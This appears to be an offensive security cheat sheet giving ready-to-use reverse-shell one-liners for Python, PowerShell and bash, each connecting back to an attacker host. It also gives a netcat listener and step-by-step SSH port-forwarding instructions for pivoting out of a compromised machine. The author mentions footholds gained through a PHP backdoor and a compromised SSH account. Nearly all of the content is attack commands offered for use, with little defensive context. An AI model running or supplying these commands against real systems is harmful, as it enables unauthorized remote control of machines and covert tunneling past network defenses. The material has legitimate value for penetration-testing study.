## Reverse Shell for Windows, Linux, and Python

A reverse shell is a valuable tool for gaining access to a target, allowing you to have a shell connection to execute and try commands. I used Weevely, a simple backdoor.php on a insecure ftp server, and I used a compromised ssh account. 

There are a few different commands t0 use based on your target platform, 

NOTE: These commands assume you are attacking with a linux system

Command for receiving Shell:

```nc -nlvp port```

![image](https://user-images.githubusercontent.com/70958837/227789147-54c6142b-41ec-48de-afa7-5453b766b6d6.png)

Command's, to be run from the target, to gain shell:

Python: 

```python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'```

![image](https://user-images.githubusercontent.com/70958837/227789224-804731fb-4948-4776-ac8b-f20674cbfab7.png)


Powershell:

Note: requires windows defender to be disabled

```powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"```

![image](https://user-images.githubusercontent.com/70958837/227789329-58522eb3-0120-407f-b386-af529d6ec40a.png)

Linux:

```/bin/bash -i >& /dev/tcp/ATTACKERIP/ATTACKERPORT 0>&1```

![image](https://user-images.githubusercontent.com/70958837/227789472-100101f6-f845-4126-8b65-275792605975.png)


# SSH Single Port Tunneling

Single port tunneling is a very useful tool if you don't have direct access to the system you are trying to exploit, but if you have a middle-man type system such as a foothold on a firewall. With these methods we can create a tunnel to send traffic from a specific port, such as web back to a external host, such as an attacker.

If you have SSH access to the target, then this is very easy, just use the following command with the following rules:

0.0.0.0:_OPENPORT_:_TARGET_:_FORWARDEDPORT_

```ssh -N -L 0.0.0.0:9090:10.0.1.0:80 user@10.0.1.0```

With this you can forward web traffic from the target, allowing exploits to be run

IF you only have a reverse shell on the target this gets a tad bit more complicated

1) Once you have your reverse shell foothold, you will wan to create a basic burner account on your local system, with a home directory and a password. This account is going to be accessible from the target, via SSH Key, so it is very important this user is completely unprivileged. 

2) Now with the following command we can generate SSH Keys without an interactive prompt:

Make a new directory for the keys to be made, on the target system, with the name of the burner user for ease of remeberance

Now run the following:

```ssh-keygen -N "" -C _USERNAME_ -f _UNSERNAME_```

Maker sure the USERNAME matches the burner account you made

3) Now switch to the burner user on Kali, and from their home directory make a folder called ".ssh"

4) In here make a new file called 'authorized_keys' and paste the public key content from the target in this file.

5) Now with the following command from the target, via your reverse shell you can achieve the same results as above without SSH access.

```ssh -o StrictHostKeyChecking=no -T -R 9090:localhost:80 USERNAME@10.0.1.0 -i USERNAME

Again use the same username as the user you created here and fill the first port number with the new port your using, and the second with the port you are forwarding.

Now you have access to the target via the tunnel, and you can access the content.
